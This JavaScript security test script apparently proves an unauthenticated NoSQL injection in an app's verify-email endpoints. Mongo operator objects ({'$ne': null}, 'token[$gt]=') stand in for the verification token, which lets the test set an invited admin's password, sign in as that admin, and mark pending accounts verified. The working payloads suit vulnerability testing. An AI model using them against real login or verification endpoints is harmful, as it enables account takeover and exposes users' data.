// Unauthenticated: the verification token is passed to Mongo as-is, so an
// operator object matches any pending invitation. No token is needed to set
// the password of an invited admin and sign in as them.
const { run } = require('./_harness');
run('03 unauthenticated NoSQL injection in /api/auth/verify-email-and-set-password', async (ctx, r) => {
  const { User } = ctx.models;
  // An invited conference admin who has not set a password yet (what POST /api/users creates).
  const invited = await User.create({
    name: 'Invited Conf Admin', email: 'invited-conf@test.invalid', verified: false,
    conferenceAssignments: [{ conference: ctx.orgs.confB1._id, role: ctx.roles.conference_admin._id }],
    emailVerificationToken: require('crypto').randomBytes(32).toString('hex'),
    emailVerificationExpires: new Date(Date.now() + 72 * 3600e3),
  });

  const probe = await ctx.agent.post('/api/auth/check-verification-token').send({ token: 'not-the-token' });
  r.step('control: a wrong token string', `HTTP ${probe.status} "${probe.body.message}"`, 'HTTP 400', probe.status !== 400);

  const pw = 'Attacker!Owns#This2026';
  const res = await ctx.agent.post('/api/auth/verify-email-and-set-password')
    .send({ token: { $ne: null }, password: pw });
  r.step('POST verify-email-and-set-password with token = {"$ne": null} (no real token)',
    `HTTP ${res.status} ${JSON.stringify(res.body)}`, 'HTTP 400 "Invalid verification token"', res.status === 200);

  const signin = await ctx.agent.post('/api/auth/signin').send({ email: invited.email, password: pw });
  r.step('sign in as the invited conference admin with the attacker password',
    `HTTP ${signin.status} role=${signin.body?.data?.role?.name}`, 'HTTP 401', signin.status === 200);

  // Same flaw, form-encoded, on the plain verify endpoint (marks any pending account verified + leaks its email)
  const invited2 = await User.create({
    name: 'Invited Two', email: 'invited-two@test.invalid', verified: false,
    emailVerificationToken: require('crypto').randomBytes(32).toString('hex'),
    emailVerificationExpires: new Date(Date.now() + 72 * 3600e3),
  });
  const res2 = await ctx.agent.post('/api/auth/verify-email').type('form').send('token[$gt]=');
  r.step('POST verify-email form-encoded token[$gt]= ',
    `HTTP ${res2.status} ${JSON.stringify(res2.body)}`, 'HTTP 400', res2.status === 200);
  void invited2;
});
